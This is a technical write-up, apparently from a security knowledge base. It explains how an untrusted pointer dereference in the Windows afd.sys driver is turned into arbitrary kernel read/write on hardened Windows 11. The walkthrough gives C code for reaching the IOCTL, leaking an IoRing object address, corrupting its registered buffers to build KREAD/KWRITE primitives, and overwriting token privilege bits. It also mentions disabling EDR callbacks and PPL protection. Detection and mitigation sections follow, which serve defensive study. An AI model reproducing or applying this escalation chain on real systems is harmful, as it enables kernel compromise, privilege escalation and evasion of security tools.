# AFD.sys arbitrary pointer deref -> R/W (Win11, post-patch class)

> A user-supplied pointer dereferenced unvalidated inside a WinSock/AFD-class kernel driver gives a write-what/read-where seed that, on a fully-hardened Windows 11 (VBS/HVCI + kCFG), is grown into a data-only arbitrary kernel read/write instead of shellcode execution.

## Mechanism

!!! note "Why an untrusted pointer dereference is a full R/W seed under HVCI"
    The Ancillary Function Driver for WinSock (`afd.sys`) brokers `Winsock` calls
    into the kernel. Several `afd.sys` IOCTL handlers take a structure from
    user mode that contains an *embedded pointer* (socket-descriptor metadata,
    an output buffer, a context object) and dereference it without first
    validating that it points into user space or is otherwise trustworthy.
    Microsoft tracks this as **CWE-822, untrusted pointer dereference**; recent
    representatives are **CVE-2025-49661** and **CVE-2025-60719** (AFD WinSock
    LPE, all supported Windows 11 builds). The same primitive class appears in
    third-party drivers, e.g. AMD `atdcm64a.sys`, where HN Security published a
    full Windows 11 chain.

    The invariant the bug breaks: **a kernel routine must treat every pointer it
    reads out of a user-controlled buffer as hostile** (probe it, or only ever
    interpret it as a handle/offset, never as a kernel pointer). When that
    invariant fails, the attacker controls the *address* the kernel reads or
    writes. That alone is `*p` / `*p = x` with attacker-chosen `p` — a
    write-what-where or read-where seed.

    On a legacy box that seed is usually escalated to RIP control: corrupt a
    function pointer, pivot, ROP. On **Windows 11 with VBS/HVCI** that path is
    dead — HVCI enforces W^X in the EPT, so no attacker page is ever both
    writable and executable, and **kCFG** validates the targets of kernel
    indirect calls. The post-patch class therefore *abandons code execution*
    and stays data-only:

    1. Turn the single seed write into a *stable, repeatable* arbitrary R/W by
       corrupting a kernel object whose fields are themselves
       address+length pairs the kernel will honor — the `IoRing` registered
       buffer array (`_IORING_OBJECT.RegBuffers`, an array of
       `_IOP_MC_BUFFER_ENTRY{ Address; Length; ... }`).
    2. Point a `RegBuffers` entry's `Address` at any kernel VA, then use
       `BuildIoRingReadFile` / `BuildIoRingWriteFile` against a named pipe to
       move bytes in or out of that kernel address — a clean, HVCI-legal R/W.
    3. Use the R/W for **data-only privilege escalation**: flip
       `_TOKEN.Privileges` bits, swap a token pointer, clear an EDR kernel
       callback, or toggle a process `PS_PROTECTION` (PPL). No code page is
       ever made executable, so HVCI never fires.

    The seed write itself is made kCFG-safe with a *call-less* gadget such as
    `nt!DbgkpTriageDumpRestoreState`, which performs a controlled 8-byte write
    (`[RCX+0x10] -> [RDX+0x2078]`) using only register-fed data — a legitimate
    function entry, so kCFG is satisfied.

## Walkthrough

The driver-specific trigger differs per CVE; the *conversion* to R/W is the
reusable, post-patch part. The HN Security write-up demonstrates the full
chain against `atdcm64a.sys`; the AFD-class CVEs (CVE-2025-49661 /
CVE-2025-60719) supply the same untrusted-pointer-dereference seed from a
`Winsock`/`afd.sys` IOCTL.

Step 1 — reach the vulnerable handler. Open the device and issue the IOCTL
whose input structure contains the unvalidated pointer:

```c
HANDLE h = CreateFileW(L"\\\\.\\Afd", GENERIC_READ|GENERIC_WRITE,
                       0, NULL, OPEN_EXISTING, FILE_FLAG_OVERLAPPED, NULL);

// Input buffer embeds an attacker-controlled kernel pointer in the
// socket-descriptor metadata field the handler dereferences unvalidated.
DeviceIoControl(h, IOCTL_AFD_VULN, &in, sizeof(in), &out, sizeof(out), &ret, NULL);
// -> kernel does *(attacker_ptr) or *(attacker_ptr) = controlled  (the seed)
```

Step 2 — leak the IoRing object address. Create an `IoRing` and resolve its
kernel object address via `NtQuerySystemInformation`
(`SystemHandleInformation`-style enumeration), exactly as HN Security's
`GetKAddrFromHandle()` does:

```c
HIORING ring;
IORING_CREATE_FLAGS flags = {0};
CreateIoRing(IORING_VERSION_3, flags, 1, 1, &ring);
// GetKAddrFromHandle() -> NtQuerySystemInformation -> kernel VA of _IORING_OBJECT
ULONG_PTR ioringKaddr = GetKAddrFromHandle(ring);
```

Step 3 — use the seed write (kCFG-safe gadget) to overwrite
`_IORING_OBJECT.RegBuffers` so it points at a *user-mode* fake array of
`_IOP_MC_BUFFER_ENTRY`:

```c
// nt!DbgkpTriageDumpRestoreState: writes [RCX+0x10] to [RDX+0x2078]
// Aim it so RegBuffers (and RegBuffersCount) point at fake_buffers[] in user mem.
struct _IOP_MC_BUFFER_ENTRY fake_buffers[1];   // { Address; Length; ... }
```

Step 4 — arbitrary read / write via the registered buffer:

```c
// KREAD(target):  pull kernel bytes out through a pipe
fake_buffers[0].Address = (PVOID)target_kaddr;
fake_buffers[0].Length  = len;
BuildIoRingWriteFile(ring, pipeWriteHandle, /*regbuf idx*/0, len, 0, 0, 0);
SubmitIoRing(ring, 1, 0, NULL);
ReadFile(pipeReadHandle, leak, len, &n, NULL);   // leak == kernel bytes

// KWRITE(target): push attacker bytes from a pipe into kernel memory
WriteFile(pipeWriteHandle, payload, len, &n, NULL);
fake_buffers[0].Address = (PVOID)target_kaddr;
BuildIoRingReadFile(ring, pipeReadHandle, 0, len, 0, 0, 0);
SubmitIoRing(ring, 1, 0, NULL);                  // kernel target now == payload
```

Step 5 — data-only privilege escalation. With KREAD/KWRITE, locate the current
process `_EPROCESS`, read `Token`, and enable every privilege bit:

```c
// _TOKEN.Privileges at token + 0x40 (Present/Enabled/EnabledByDefault bitmaps)
UINT64 priv = KREAD64(tokenAddr + 0x40);
KWRITE64(tokenAddr + 0x40 + 0x00, 0x0000001ff2ffffbc); // Present
KWRITE64(tokenAddr + 0x40 + 0x08, 0x0000001ff2ffffbc); // Enabled
```

Expected result: the calling process now holds (e.g.) `SeDebugPrivilege` and
the rest of the privilege set, despite VBS/HVCI/kCFG all being enabled — no
executable kernel page was ever created.

??? example "Why the gadget choice matters under kCFG"
    kCFG only validates that an indirect *call* lands on a registered function
    entry; it does not constrain what that function then does with its
    arguments. `nt!DbgkpTriageDumpRestoreState` is a legitimate entry that
    happens to perform a register-controlled 8-byte store
    (`[RCX+0x10] -> [RDX+0x2078]`). Calling it through the corrupted pointer
    is a valid kCFG target, yet yields a controlled kernel write — the single
    write needed to redirect `RegBuffers`. From there all further R/W is
    `IoRing` data flow, which involves no indirect calls at all.

The post-R/W stage (token privilege bitmap overwrite, token swap, PPL toggle,
EDR callback removal) is a generic data-only escalation applied once a stable
arbitrary kernel read/write exists.

## Detection

- **Driver Blocklist / WDAC**: vulnerable third-party drivers
  (`atdcm64a.sys` and similar BYOVD signers) are covered by Microsoft's
  recommended vulnerable-driver blocklist; enable it.
- **ETW / EDR telemetry**: unusual `IoRing` creation followed by
  `NtQuerySystemInformation` handle enumeration and named-pipe I/O from a
  non-system process is a strong data-only-exploit signal, since legitimate
  software rarely resolves its own `IoRing` kernel address.
- **AFD IOCTL anomalies**: unexpected `\Device\Afd` IOCTL codes or input
  buffers carrying kernel-range pointer values.

## Mitigation

- Apply the AFD WinSock patches (CVE-2025-49661, CVE-2025-60719 and later).
- Enable **VBS + HVCI** and **kernel CFG / kCFG** — they do not stop this
  data-only chain by themselves but eliminate the far easier code-execution
  variants and force the attacker onto the harder R/W path.
- Restrict `IoRing` registered-buffer abuse: recent Windows builds hardened
  `_IORING_OBJECT` handling; keep current.
- Microsoft's **vulnerable driver blocklist** + **Smart App Control** raise the
  bar for the BYOVD seed.

## References

- [HN Security — From arbitrary pointer dereference to arbitrary read/write in latest Windows 11](https://hnsecurity.it/blog/from-arbitrary-pointer-dereference-to-arbitrary-read-write-in-latest-windows-11/)
- [HN Security — Exploiting AMD atdcm64a.sys arbitrary pointer dereference (Part 1)](https://hnsecurity.it/blog/exploiting-amd-atdcm64a-sys-arbitrary-pointer-dereference-part-1/)
- [ZeroPath — Windows AFD.sys Privilege Escalation: CVE-2025-49661 Untrusted Pointer Dereference](https://zeropath.com/blog/windows-afd-cve-2025-49661-pointer-dereference)
- [NVD — CVE-2025-49661 (AFD WinSock untrusted pointer dereference, CWE-822)](https://nvd.nist.gov/vuln/detail/CVE-2025-49661)
